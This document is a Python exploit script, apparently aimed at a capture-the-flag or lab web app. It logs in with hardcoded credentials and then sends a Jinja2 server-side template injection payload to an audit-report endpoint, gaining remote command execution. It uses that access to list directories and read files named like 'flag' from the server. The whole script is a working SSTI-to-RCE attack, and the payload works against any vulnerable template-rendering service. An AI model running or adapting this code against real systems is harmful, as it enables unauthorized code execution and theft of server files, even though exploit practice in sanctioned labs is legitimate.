import json, urllib.request, traceback

BASE='https://21ef652b-0b43-4745-8a89-757408533160.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def req(method, path, body=None, token=None):
    h={'User-Agent':UA,'Content-Type':'application/json'}
    if token: h['Authorization']='Bearer '+token
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=40) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:4000]
    except Exception as e:
        return -1, 'ERR '+repr(e)
def rce(cmd, token, docid):
    tpl="{{ cycler.__init__.__globals__.os.popen(%s).read() }}" % json.dumps(cmd)
    s,b=req('POST','/api/audit/report',{'documentId':docid,'document_id':docid,'template':tpl,'output_format':'text','format':'text'},token=token)
    try:
        return json.loads(b).get('rendered', b[:2000])
    except Exception:
        return str(s)+' '+b[:2000]
try:
    s,b=req('POST','/api/auth/login',{'email':'alice@vaultsync.io','password':'Password123!'})
    token=json.loads(b)['token']
    s,b=req('GET','/api/documents',token=token)
    docid=json.loads(b)['documents'][0]['id']
    log('FIND', rce("ls -la / /app 2>/dev/null; find / -maxdepth 4 -iname '*flag*' -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null", token, docid))
    log('CAT_GLOBS', rce("cat /flag* /app/flag* /srv/flag* /home/*/flag* /root/flag* /tmp/flag* 2>/dev/null", token, docid))
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('ce-rce.txt','w').write('\n\n'.join(out))
